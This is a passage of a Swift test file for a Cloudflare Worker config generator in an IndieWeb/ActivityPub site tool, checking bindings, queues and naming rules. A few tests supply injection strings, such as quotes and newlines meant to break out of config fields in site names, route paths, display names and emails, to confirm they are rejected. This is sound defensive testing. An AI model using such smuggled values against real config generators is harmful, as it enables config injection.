// Tests/AnglesiteCoreTests/WorkerCompositionTests.swift
import Testing
import Foundation
@testable import AnglesiteCore

private func worker(_ id: String, d1: Bool, kv: Bool, r2: Bool) -> WorkerDescriptor {
    WorkerDescriptor(
        id: id, displayName: id, description: "test fixture", group: "test",
        binding: .settingsActivated, resources: .init(needsD1: d1, needsKV: kv, needsR2: r2)
    )
}

private func runningExperiment(
    id: String = "homepage-hero",
    page: String = "/",
    goalKind: String = "pageview",
    goalPath: String? = "/contact/thanks/",
    status: String = "running"
) -> DomainConfig.Experiments.Experiment {
    .init(
        id: id, name: "Homepage headline", page: page,
        variant: .init(id: "b", name: "Fresh eggs headline", page: "/x/\(id)/b/"),
        split: 0.5,
        goal: .init(kind: goalKind, path: goalPath),
        status: status
    )
}

private let genericD1KVWorker = worker("generic-d1kv-fixture", d1: true, kv: true, r2: false)
private let indieauthWorker = worker("indieauth", d1: true, kv: true, r2: false)
private let micropubWorker = worker("micropub", d1: true, kv: true, r2: true)
private let websubWorker = worker("websub", d1: true, kv: true, r2: false)
private let microsubWorker = worker(WorkerComposition.microsubWorkerID, d1: true, kv: false, r2: false)
private let v2Workers = [genericD1KVWorker, indieauthWorker]
private let v3Workers = [genericD1KVWorker, indieauthWorker, micropubWorker, websubWorker]
private let webmentionWorker = worker(WorkerComposition.webmentionWorkerID, d1: false, kv: false, r2: false)
private let solidOidcWorker = worker(WorkerComposition.solidOidcWorkerID, d1: true, kv: false, r2: false)
private let solidPodWorker = worker(WorkerComposition.solidPodWorkerID, d1: false, kv: false, r2: true)
private let webdavWorker = worker(WorkerComposition.webdavWorkerID, d1: false, kv: false, r2: true)

private extension WorkerComposition.Composition {
    /// The static site's `cloudflare.config.ts`, with `"unset"` for a D1 or KV ID that isn't there yet.
    func script() throws -> String {
        var worker = try #require(staticSiteWorker)
        worker.bindings.env = worker.bindings.env.map { entry in
            switch entry.binding {
            case .d1(let name, nil): .init(name: entry.name, binding: .d1(databaseName: name, id: "unset"))
            case .kv(nil): .init(name: entry.name, binding: .kv(id: "unset"))
            default: entry
            }
        }
        return try CloudflareConfigScript.render(worker)
    }
}

@Suite("WorkerComposition")
struct WorkerCompositionTests {
    @Test("composes static assets and no social features")
    func staticOnly() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site",
            workers: []
        ).script()
        #expect(script.contains("    name: \"my-site\""))
        #expect(!script.contains("entrypoint:"))
        #expect(!script.contains("bindings.d1("))
    }

    @Test("mcpEnabled alone composes a Worker on an otherwise static-only site and claims /mcp")
    func mcpEnabledComposesWorker() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site",
            workers: [],
            mcpEnabled: true
        ).script()
        #expect(script.contains("entrypoint: \"../../worker/worker.ts\""))
        #expect(script.contains("ASSETS: bindings.assets("))
        #expect(script.contains("runWorkerFirst: [\"/mcp\"]"))
    }

    @Test("mcpEnabled false on an otherwise static-only site composes no Worker")
    func mcpDisabledStaysStatic() throws {
        let script = try WorkerComposition.compose(siteName: "my-site", workers: []).script()
        #expect(!script.contains("entrypoint: \"../../worker/worker.ts\""))
        #expect(!script.contains("runWorkerFirst"))
    }

    @Test("composes webmention + indieauth (D1 + KV yes, R2 no)")
    func withSocialFeatures() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site",
            workers: [genericD1KVWorker, indieauthWorker]
        ).script()
        #expect(script.contains("    name: \"my-site\""))
        #expect(script.contains("bindings.d1("))
        #expect(script.contains(" DB: bindings.d1("))
        #expect(script.contains(" AUTH_DB: bindings.d1("))
        #expect(script.contains("bindings.kv("))
        #expect(script.contains("SOCIAL_KV: bindings.kv("))
        #expect(script.contains("ASSETS: bindings.assets("))
        // No route claims → no runWorkerFirst at all (#746): unclaimed paths stay asset-first,
        // and the worker still receives its endpoints via Cloudflare's asset-miss fallback.
        #expect(!script.contains("runWorkerFirst"))
        #expect(script.contains("observability: {"))
        #expect(!script.contains("bindings.r2("))
    }

    @Test("composes V-2 workers (D1 yes, R2 no — micropub is V-3)")
    func v2Features() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site",
            workers: v2Workers
        ).script()
        #expect(script.contains("bindings.d1("))
        #expect(script.contains("bindings.kv("))
        #expect(!script.contains("bindings.r2("))
    }

    @Test("composes V-3 workers (D1 + R2 — micropub needs media)")
    func v3Features() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site",
            workers: v3Workers
        ).script()
        #expect(script.contains("bindings.d1("))
        #expect(script.contains("bindings.kv("))
        #expect(script.contains("bindings.r2("))
        #expect(script.contains("MEDIA: bindings.r2("))
    }

    @Test("writes provisioned Cloudflare resource ids into the Worker config")
    func provisionedResources() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site",
            workers: v3Workers,
            resources: .init(d1DatabaseID: "d1-id", kvNamespaceID: "kv-id", r2BucketName: "custom-media")
        ).script()

        #expect(script.contains("id: \"d1-id\""))
        #expect(script.contains("bindings.kv({ id: \"kv-id\" })"))
        #expect(script.contains("bindings.r2({ name: \"custom-media\" })"))
    }

    @Test("rejects site names containing unsafe characters")
    func rejectsInvalidSiteName() {
        #expect(throws: WorkerComposition.ConfigError.self) {
            try WorkerComposition.compose(
                siteName: "my\"site\ninjected",
                workers: []
            )
        }
    }

    // MARK: - Cloudflare's naming rules (#1750)

    /// Mirrors Cloudflare's two rules that stopped every local Worker session on a UUID-identified
    /// site (#1750): the Worker's name must be lowercase alphanumerics/underscores/dashes, and every
    /// bucket name lowercase alphanumerics/hyphens, 3–63 characters, starting and ending
    /// alphanumeric. Written independently of `WorkerSiteName`'s own validators so this test checks
    /// the *generated file*, not that the generator agrees with itself.
    private func namingProblems(in script: String) -> [String] {
        [
            (#"\n    name: "([^"]*)","#, #"^[a-z0-9_][a-z0-9_-]*$"#),
            (#"bindings\.r2\(\{ name: "([^"]*)" "#, #"^[a-z0-9][a-z0-9-]{1,61}[a-z0-9]$"#),
        ].flatMap { pattern, rule in
            let names = (try? NSRegularExpression(pattern: pattern))?
                .matches(in: script, range: NSRange(script.startIndex..., in: script))
                .compactMap { Range($0.range(at: 1), in: script).map { String(script[$0]) } } ?? []
            return names.isEmpty ? ["nothing matches \(pattern)"] : names.filter {
                $0.range(of: rule, options: .regularExpression) == nil
            }
        }
    }

    @Test("a raw uppercase UUID site id is refused up front (#1750)")
    func rejectsRawUUIDSiteID() {
        #expect(throws: WorkerComposition.ConfigError.self) {
            try WorkerComposition.compose(
                siteName: "F0EF6A17-9948-4157-98CE-A6D8234BA0AF",
                workers: [solidPodWorker]
            )
        }
    }

    @Test("a UUID site id run through WorkerSiteName generates names that Cloudflare's rules accept (#1750)")
    func derivedUUIDSiteNamePassesNamingRules() throws {
        let siteName = WorkerSiteName.derive(from: "F0EF6A17-9948-4157-98CE-A6D8234BA0AF")
        // solid-pod (BLOBS) + micropub (MEDIA) exercise both derived-bucket emission sites; the
        // rest of v3 covers the D1/queue names alongside.
        let script = try WorkerComposition.compose(
            siteName: siteName,
            workers: v3Workers + [solidPodWorker, webdavWorker]
        ).script()
        #expect(script.contains("    name: \"f0ef6a17-9948-4157-98ce-a6d8234ba0af\""))
        #expect(script.contains("bindings.r2({ name: \"f0ef6a17-9948-4157-98ce-a6d8234ba0af-pod-blobs\" })"))
        #expect(script.contains("bindings.r2({ name: \"f0ef6a17-9948-4157-98ce-a6d8234ba0af-media\" })"))
        #expect(namingProblems(in: script).isEmpty, "\(namingProblems(in: script))")
    }

    @Test("the longest allowed derived name still yields valid bucket names")
    func maxLengthDerivedNamePassesNamingRules() throws {
        let siteName = WorkerSiteName.derive(from: String(repeating: "x", count: 200))
        let script = try WorkerComposition.compose(
            siteName: siteName,
            workers: [micropubWorker, solidPodWorker]
        ).script()
        #expect(namingProblems(in: script).isEmpty, "\(namingProblems(in: script))")
    }

    @Test("a provisioned R2 bucket name that breaks Cloudflare's rule is refused")
    func rejectsInvalidProvisionedBucketName() {
        #expect(throws: WorkerComposition.ConfigError.self) {
            try WorkerComposition.compose(
                siteName: "my-site",
                workers: [micropubWorker],
                resources: .init(r2BucketName: "Bad_Bucket")
            )
        }
    }

    @Test("a mixed-case site name is refused (Cloudflare requires lowercase)")
    func rejectsMixedCaseSiteName() {
        #expect(throws: WorkerComposition.ConfigError.self) {
            try WorkerComposition.compose(siteName: "MySite", workers: [])
        }
    }

    @Test("inboxCaptureEnabled adds an INBOX_KV binding and names the Worker's code even with no @dwk/* workers")
    func inboxCaptureAddsKVBinding() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [], inboxCaptureEnabled: true).script()
        #expect(script.contains("entrypoint: \"../../worker/worker.ts\""))
        #expect(script.contains("INBOX_KV: bindings.kv("))
    }

    @Test("inboxCaptureEnabled fills the provisioned namespace id when given")
    func inboxCaptureFillsProvisionedID() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [], inboxCaptureEnabled: true, inboxKVNamespaceID: "abc123").script()
        #expect(script.contains("INBOX_KV: bindings.kv({ id: \"abc123\" })"))
    }

    @Test("inboxCaptureEnabled false omits the INBOX_KV binding")
    func inboxCaptureDisabledOmitsBinding() throws {
        let script = try WorkerComposition.compose(siteName: "my-site", workers: []).script()
        #expect(!script.contains("INBOX_KV"))
        #expect(!script.contains("entrypoint:"))
    }

    // MARK: - inbox forwarding (#1570)

    @Test("inboxCaptureEnabled + a plausible inboxForwardEmail emits a sendEmail binding and var")
    func inboxForwardingEmitsSendEmailBinding() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [], inboxCaptureEnabled: true, inboxForwardEmail: "owner@example.com").script()
        #expect(script.contains("bindings.sendEmail("))
        #expect(script.contains("SEND_EMAIL: bindings.sendEmail("))
        #expect(script.contains("destinationAddress: \"owner@example.com\""))
        #expect(script.contains("INBOX_FORWARD_EMAIL: bindings.text(\"owner@example.com\")"))
    }

    @Test("inboxForwardEmail nil omits the sendEmail binding and var")
    func inboxForwardingOmittedWithoutEmail() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [], inboxCaptureEnabled: true).script()
        #expect(!script.contains("sendEmail"))
        #expect(!script.contains("INBOX_FORWARD_EMAIL"))
    }

    @Test("inboxForwardEmail is ignored when inboxCaptureEnabled is false")
    func inboxForwardingIgnoredWhenCaptureDisabled() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [], inboxForwardEmail: "owner@example.com").script()
        #expect(!script.contains("sendEmail"))
        #expect(!script.contains("INBOX_FORWARD_EMAIL"))
    }

    @Test("an implausible inboxForwardEmail (no @) omits the sendEmail binding and var")
    func inboxForwardingOmittedForImplausibleEmail() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [], inboxCaptureEnabled: true, inboxForwardEmail: "not-an-email").script()
        #expect(!script.contains("sendEmail"))
        #expect(!script.contains("INBOX_FORWARD_EMAIL"))
    }

    @Test("a unsafe inboxForwardEmail (embedded quote) omits the sendEmail binding and var")
    func inboxForwardingOmittedForUnsafeEmail() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [], inboxCaptureEnabled: true,
            inboxForwardEmail: "owner\"@example.com").script()
        #expect(!script.contains("sendEmail"))
        #expect(!script.contains("INBOX_FORWARD_EMAIL"))
    }

    @Test("route claims emit deterministic, sorted, deduplicated runWorkerFirst entries")
    func selectiveRunWorkerFirst() throws {
        let claims = [
            WorkerRouteClaim(path: "/token", match: .exact, methods: ["POST"], handler: "indieauth"),
            WorkerRouteClaim(path: "/authorize", match: .exact, methods: ["GET", "POST"], handler: "indieauth"),
            WorkerRouteClaim(path: "/authorize", match: .exact, methods: ["GET", "POST"], handler: "indieauth"),
            WorkerRouteClaim(
                path: "/.well-known/acme-challenge", match: .prefix, methods: ["GET"], handler: "acme",
                specificationURL: URL(string: "https://www.rfc-editor.org/rfc/rfc8555")),
        ]
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [indieauthWorker], routeClaims: claims).script()
        #expect(script.contains(
            #"runWorkerFirst: ["/.well-known/acme-challenge", "/.well-known/acme-challenge/*", "/authorize", "/token"]"#
        ))
        // Regeneration is byte-stable regardless of claim order.
        let regenerated = try WorkerComposition.compose(
            siteName: "my-site", workers: [indieauthWorker], routeClaims: claims.reversed()).script()
        #expect(script == regenerated)
    }

    @Test("runWorkerFirst is omitted entirely when there are no active dynamic routes")
    func omitsRunWorkerFirstWithoutClaims() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [genericD1KVWorker, indieauthWorker]).script()
        #expect(!script.contains("runWorkerFirst"))
        #expect(script.contains("ASSETS: bindings.assets("))
    }

    @Test("inbox capture claims /inbox as a worker-first route")
    func inboxCaptureClaimsRoute() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [], inboxCaptureEnabled: true).script()
        #expect(script.contains(#"runWorkerFirst: ["/inbox"]"#))
    }

    @Test("withCatalogClaims leaves claims untouched on a static-only site (#1659)")
    func withCatalogClaimsNoOpWhenStatic() {
        let claims = [WorkerRouteClaims.OwnedClaim(owner: "indieauth", claim: WorkerComposition.mcpRouteClaim)]
        let result = WorkerComposition.withCatalogClaims(claims, workers: [])
        #expect(result == claims)
    }

    @Test("withCatalogClaims appends both catalog claims once the social layer is composed (#1659, #1661)")
    func withCatalogClaimsAppendsWhenSocial() {
        let result = WorkerComposition.withCatalogClaims([], workers: [indieauthWorker])
        #expect(result.map(\.owner) == [WorkerComposition.apiCatalogOwnerID, WorkerComposition.aiCatalogOwnerID])
        #expect(result.map(\.claim) == [WorkerComposition.apiCatalogRouteClaim, WorkerComposition.aiCatalogRouteClaim])
    }

    @Test("the catalog claims reach runWorkerFirst via compose (#1659, #1661)")
    func catalogClaimsReachRunWorkerFirst() throws {
        let owned = WorkerRouteClaims.wellKnownClaims(
            WorkerComposition.withCatalogClaims([], workers: [indieauthWorker]))
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [indieauthWorker], routeClaims: owned.map(\.claim)).script()
        #expect(script.contains(#""/.well-known/api-catalog""#))
        #expect(script.contains(#""/.well-known/ai-catalog.json""#))
    }

    @Test("static-only sites emit no runWorkerFirst")
    func staticOnlyOmitsRunWorkerFirst() throws {
        let script = try WorkerComposition.compose(siteName: "my-site", workers: []).script()
        #expect(!script.contains("runWorkerFirst"))
    }

    @Test("an unvalidated route claim path is refused, not written")
    func rejectsInvalidRouteClaim() {
        let hostile = WorkerRouteClaim(
            path: "/a\"]\ninjected = true", match: .exact, methods: ["GET"], handler: "x")
        #expect(throws: WorkerComposition.ConfigError.self) {
            try WorkerComposition.compose(
                siteName: "my-site", workers: [indieauthWorker], routeClaims: [hostile])
        }
    }

    @Test("composition runs full claim validation, not just path syntax")
    func rejectsSemanticallyInvalidRouteClaim() {
        // Valid path, invalid methods (HEAD without paired GET) — only full validation catches it.
        let headOnly = WorkerRouteClaim(
            path: "/status", match: .exact, methods: ["HEAD"], handler: "x")
        #expect(throws: WorkerComposition.ConfigError.self) {
            try WorkerComposition.compose(
                siteName: "my-site", workers: [indieauthWorker], routeClaims: [headOnly])
        }
    }

    @Test("webmention receive adds a WEBMENTION_INBOX D1 binding on the shared database")
    func webmentionAddsInboxBinding() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site",
            workers: [webmentionWorker],
            resources: .init(d1DatabaseID: "d1-id")
        ).script()
        #expect(script.contains(" WEBMENTION_INBOX: bindings.d1("))
        #expect(script.contains("id: \"d1-id\""))
    }

    @Test("no webmention worker means no WEBMENTION_INBOX binding")
    func noWebmentionOmitsInboxBinding() throws {
        let script = try WorkerComposition.compose(siteName: "my-site", workers: [indieauthWorker]).script()
        #expect(!script.contains("WEBMENTION_INBOX"))
    }

    @Test("webmention receive adds queue producer/consumer blocks")
    func webmentionAddsQueueBlocks() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site",
            workers: [webmentionWorker],
            resources: .init(queueName: "my-site-webmention")
        ).script()
        #expect(script.contains("bindings.queue("))
        #expect(script.contains("triggers.queue("))
        #expect(script.contains("triggers.queue({ name: \"my-site-webmention\""))
        #expect(script.contains("WEBMENTION_QUEUE: bindings.queue("))
    }

    @Test("webmention queue name defaults to a deterministic placeholder before provisioning")
    func webmentionQueueDefaultsUnprovisioned() throws {
        let script = try WorkerComposition.compose(siteName: "my-site", workers: [webmentionWorker]).script()
        #expect(script.contains("triggers.queue({ name: \"my-site-webmention\""))
    }

    @Test("websub adds a WEBSUB_DB D1 binding on the shared database")
    func websubAddsStoreBinding() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site",
            workers: [websubWorker],
            resources: .init(d1DatabaseID: "d1-id")
        ).script()
        #expect(script.contains(" WEBSUB_DB: bindings.d1("))
        #expect(script.contains("id: \"d1-id\""))
    }

    @Test("no websub worker means no WEBSUB_DB binding or websub queue")
    func noWebsubOmitsHubBindings() throws {
        let script = try WorkerComposition.compose(siteName: "my-site", workers: [webmentionWorker]).script()
        #expect(!script.contains("WEBSUB_DB"))
        #expect(!script.contains("WEBSUB_QUEUE"))
        #expect(!script.contains("my-site-websub"))
    }

    @Test("websub adds its own queue producer/consumer blocks, separate from webmention's")
    func websubAddsQueueBlocks() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site",
            workers: [webmentionWorker, websubWorker],
            resources: .init(queueName: "my-site-webmention", websubQueueName: "my-site-websub")
        ).script()
        #expect(script.contains("WEBMENTION_QUEUE: bindings.queue("))
        #expect(script.contains("triggers.queue({ name: \"my-site-webmention\""))
        #expect(script.contains("WEBSUB_QUEUE: bindings.queue("))
        #expect(script.contains("triggers.queue({ name: \"my-site-websub\""))
    }

    @Test("websub queue name defaults to a deterministic placeholder before provisioning")
    func websubQueueDefaultsUnprovisioned() throws {
        let script = try WorkerComposition.compose(siteName: "my-site", workers: [websubWorker]).script()
        #expect(script.contains("triggers.queue({ name: \"my-site-websub\""))
    }

    @Test("websub alone (no webmention) with a known site URL emits a SITE_URL var")
    func websubEmitsSiteURL() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [websubWorker], siteURL: "https://my-site.example").script()
        #expect(script.contains("SITE_URL: bindings.text(\"https://my-site.example\")"))
    }

    @Test("webmention receive with a known site URL emits a SITE_URL var")
    func webmentionEmitsSiteURL() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [webmentionWorker], siteURL: "https://my-site.example").script()
        #expect(script.contains("SITE_URL: bindings.text(\"https://my-site.example\")"))
    }

    @Test("webmention receive with no known site URL omits the var")
    func webmentionOmitsSiteURLWhenUnknown() throws {
        let script = try WorkerComposition.compose(siteName: "my-site", workers: [webmentionWorker]).script()
        #expect(!script.contains("bindings.text("))
        #expect(!script.contains("SITE_URL"))
    }

    // MARK: - Microsub reader (V-4.3, #365)

    @Test("microsub adds a MICROSUB_DB D1 binding on the shared database")
    func microsubAddsStoreBinding() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site",
            workers: [microsubWorker],
            resources: .init(d1DatabaseID: "d1-id")
        ).script()
        #expect(script.contains(" MICROSUB_DB: bindings.d1("))
        #expect(script.contains("id: \"d1-id\""))
    }

    @Test("no microsub worker means no MICROSUB_DB binding or microsub queue")
    func noMicrosubOmitsReaderBindings() throws {
        let script = try WorkerComposition.compose(siteName: "my-site", workers: [webmentionWorker]).script()
        #expect(!script.contains("MICROSUB_DB"))
        #expect(!script.contains("MICROSUB_QUEUE"))
        #expect(!script.contains("my-site-microsub"))
    }

    @Test("microsub adds its own queue producer/consumer blocks, separate from webmention's/websub's")
    func microsubAddsQueueBlocks() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site",
            workers: [webmentionWorker, websubWorker, microsubWorker],
            resources: .init(
                queueName: "my-site-webmention", websubQueueName: "my-site-websub",
                microsubQueueName: "my-site-microsub"
            )
        ).script()
        #expect(script.contains("WEBMENTION_QUEUE: bindings.queue("))
        #expect(script.contains("WEBSUB_QUEUE: bindings.queue("))
        #expect(script.contains("MICROSUB_QUEUE: bindings.queue("))
        #expect(script.contains("triggers.queue({ name: \"my-site-microsub\""))
    }

    @Test("microsub queue name defaults to a deterministic placeholder before provisioning")
    func microsubQueueDefaultsUnprovisioned() throws {
        let script = try WorkerComposition.compose(siteName: "my-site", workers: [microsubWorker]).script()
        #expect(script.contains("triggers.queue({ name: \"my-site-microsub\""))
    }

    @Test("microsub adds a Cron Trigger for the feed poller")
    func microsubAddsCronTrigger() throws {
        let script = try WorkerComposition.compose(siteName: "my-site", workers: [microsubWorker]).script()
        #expect(script.contains("triggers.scheduled({ schedule: \"0 * * * *\" })"))
    }

    @Test("no microsub worker means no Cron Trigger")
    func noMicrosubMeansNoCronTrigger() throws {
        let script = try WorkerComposition.compose(siteName: "my-site", workers: [webmentionWorker]).script()
        #expect(!script.contains("triggers.scheduled"))
    }

    @Test("microsub alone (no webmention/websub) with a known site URL emits a SITE_URL var")
    func microsubEmitsSiteURL() throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [microsubWorker], siteURL: "https://my-site.example").script()
        #expect(script.contains("SITE_URL: bindings.text(\"https://my-site.example\")"))
    }

    @Test("micropub adds a MICROPUB_DB D1 binding on the shared database")
    func micropubAddsDatabaseBinding() throws {
        let micropub = worker(WorkerComposition.micropubWorkerID, d1: true, kv: false, r2: true)
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [micropub]).script()
        #expect(script.contains(" MICROPUB_DB: bindings.d1("))
        #expect(script.contains("name: \"my-site-social\""))
    }

    @Test("no micropub worker means no MICROPUB_DB binding")
    func noMicropubMeansNoDatabaseBinding() throws {
        let script = try WorkerComposition.compose(siteName: "my-site", workers: []).script()
        #expect(!script.contains("MICROPUB_DB"))
    }

    @Test("micropub's MICROPUB_DB binding uses the provisioned database id when known")
    func micropubUsesProvisionedDatabaseID() throws {
        let micropub = worker(WorkerComposition.micropubWorkerID, d1: true, kv: false, r2: true)
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [micropub],
            resources: .init(d1DatabaseID: "d1-existing")).script()
        #expect(script.contains("MICROPUB_DB: bindings.d1({ name: \"my-site-social\", id: \"d1-existing\" })"))
    }

    @Test("activitypub adds a Durable Object binding and its export")
    func activitypubAddsDurableObjectBinding() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let script = try WorkerComposition.compose(siteName: "my-site", workers: [activitypub]).script()
        #expect(script.contains("bindings.durableObject("))
        #expect(script.contains("ACTOR: bindings.durableObject("))
        #expect(script.contains("exportName: \"ActivityPubObject\""))
        #expect(script.contains("exports.durableObject("))
        #expect(script.contains("ActivityPubObject: exports.durableObject({ storage: \"sqlite\" })"))
    }

    @Test("no activitypub worker means no Durable Object")
    func noActivitypubMeansNoDurableObjectBinding() throws {
        let script = try WorkerComposition.compose(siteName: "my-site", workers: []).script()
        #expect(!script.contains("durableObject"))
        #expect(!script.contains("exports.durableObject("))
    }

    @Test("activitypub with a known display name emits an AP_DISPLAY_NAME var")
    func activitypubWithDisplayNameEmitsVar() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [activitypub], displayName: "Alice's Blog"
        ).script()
        #expect(script.contains("AP_DISPLAY_NAME: bindings.text(\"Alice's Blog\")"))
    }

    @Test("activitypub with no known display name omits AP_DISPLAY_NAME but not other vars")
    func activitypubWithoutDisplayNameOmitsVar() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let script = try WorkerComposition.compose(siteName: "my-site", workers: [activitypub]).script()
        #expect(!script.contains("AP_DISPLAY_NAME"))
    }

    @Test("displayName and siteURL vars coexist in one env when both are known")
    func displayNameAndSiteURLCoexist() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let webmention = worker(WorkerComposition.webmentionWorkerID, d1: false, kv: false, r2: false)
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [activitypub, webmention],
            siteURL: "https://example.com", displayName: "Alice's Blog"
        ).script()
        #expect(script.contains("SITE_URL: bindings.text(\"https://example.com\")"))
        #expect(script.contains("AP_DISPLAY_NAME: bindings.text(\"Alice's Blog\")"))
    }

    @Test("a displayName containing a double quote is rejected, not written")
    func displayNameWithDoubleQuoteIsRejected() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [activitypub], displayName: "Alice\" INJECTED"
        ).script()
        #expect(!script.contains("AP_DISPLAY_NAME"))
    }

    @Test("activitypub with a known handle override emits an AP_USERNAME var")
    func activitypubWithUsernameEmitsVar() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [activitypub], apUsername: "alice"
        ).script()
        #expect(script.contains("AP_USERNAME: bindings.text(\"alice\")"))
    }

    @Test("activitypub with no handle override omits AP_USERNAME but not other vars")
    func activitypubWithoutUsernameOmitsVar() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let script = try WorkerComposition.compose(siteName: "my-site", workers: [activitypub]).script()
        #expect(!script.contains("AP_USERNAME"))
    }

    @Test("apUsername and displayName vars coexist in one env when both are known")
    func apUsernameAndDisplayNameCoexist() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [activitypub],
            displayName: "Alice's Blog", apUsername: "alice"
        ).script()
        #expect(script.contains("AP_DISPLAY_NAME: bindings.text(\"Alice's Blog\")"))
        #expect(script.contains("AP_USERNAME: bindings.text(\"alice\")"))
    }

    @Test("an apUsername containing a double quote is rejected, not written")
    func apUsernameWithDoubleQuoteIsRejected() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [activitypub], apUsername: "alice\" INJECTED"
        ).script()
        #expect(!script.contains("AP_USERNAME"))
    }

    @Test("an older actor's address and shared inbox reach the Worker, and are omitted otherwise (#2684)")
    func keptActorEmitsVars() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let kept = try WorkerComposition.compose(
            siteName: "my-site", workers: [activitypub], apActorSlug: "dwk", apSharedInbox: true).script()
        #expect(kept.contains("AP_ACTOR_SLUG: bindings.text(\"dwk\")"))
        #expect(kept.contains("AP_SHARED_INBOX: bindings.text(\"true\")"))

        let webmention = worker(WorkerComposition.webmentionWorkerID, d1: false, kv: false, r2: false)
        for script in [
            try WorkerComposition.compose(siteName: "my-site", workers: [activitypub]).script(),
            try WorkerComposition.compose(
                siteName: "my-site", workers: [webmention], apActorSlug: "dwk", apSharedInbox: true).script(),
        ] {
            #expect(!script.contains("AP_ACTOR_SLUG"))
            #expect(!script.contains("AP_SHARED_INBOX"))
        }
    }

    @Test("the setting for apps without DPoP reaches the Worker only with Micropub or Microsub (#2686)", arguments: [
        (WorkerComposition.micropubWorkerID, true, true),
        (WorkerComposition.microsubWorkerID, true, true),
        (WorkerComposition.micropubWorkerID, false, false),
        (WorkerComposition.webmentionWorkerID, true, false),
    ])
    func bearerTokensVar(workerID: String, allowed: Bool, emitted: Bool) throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [worker(workerID, d1: false, kv: false, r2: false)],
            bearerTokensSince: allowed ? "2026-12-23T23:45:00Z" : nil).script()
        #expect(script.contains("INDIEAUTH_BEARER_TOKENS_SINCE: bindings.text(\"2026-12-23T23:45:00Z\")") == emitted)
        #expect(script.contains("INDIEAUTH_BEARER_TOKENS_SINCE") == emitted)
    }

    @Test("the Mastodon API is on only while the owner has it on, and shares the sign-in database (#2687)", arguments: [true, false])
    func mastodonApiVar(isOn: Bool) throws {
        let workers = [WorkerComposition.activitypubWorkerID, WorkerComposition.indieauthWorkerID]
            + (isOn ? [WorkerComposition.mastodonApiWorkerID] : [])
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: workers.map { worker($0, d1: true, kv: false, r2: false) }).script()
        #expect(script.contains("MASTODON_API: bindings.text(\"true\")") == isOn)
        #expect(script.contains(" AUTH_DB: bindings.d1("))
        // The sign-in page counts attempts here, and no catalog entry asks for it.
        #expect(script.contains("SOCIAL_KV: bindings.kv("))
        #expect(script.contains("ACTOR: bindings.durableObject("))
    }

    @Test("contacts can sign in with Bluesky only while that is on, with the private posts it opens (#1237)", arguments: [
        (["indieauth", "micropub", "atproto-oauth"], true),
        (["indieauth", "micropub"], false),
        (["atproto-oauth"], false),
    ])
    func atprotoSignInVar(workers: [String], isOn: Bool) throws {
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: workers.map { worker($0, d1: true, kv: false, r2: false) }).script()
        #expect(script.contains("ATPROTO_SIGN_IN: bindings.text(\"true\")") == isOn)
        #expect(script.contains("ATPROTO_SIGN_IN") == isOn)
        if isOn {
            // Its sessions, and the contact list and the limit on sign-ins.
            #expect(script.contains(" AUTH_DB: bindings.d1("))
            #expect(script.contains("SOCIAL_KV: bindings.kv("))
        }
    }

    // AP_ICON (#1771): the actor's avatar, threaded the same way as AP_USERNAME.

    @Test("activitypub with a known icon emits an AP_ICON var")
    func activitypubWithIconEmitsVar() throws {
        let activitypub = worker(WorkerComposition.activitypubWorkerID, d1: false, kv: false, r2: false)
        let script = try WorkerComposition.compose(
            siteName: "my-site", workers: [activitypub], apIcon: "/apple-touch-icon.png"
        ).script()
        #expect(script.contains("AP_ICON: bindings.text(\"/apple-touch-icon.png\")"))
    }

    @Test("activitypub with no known icon omits AP_ICON")
    func activitypubWithoutIconOmitsVar() throws {
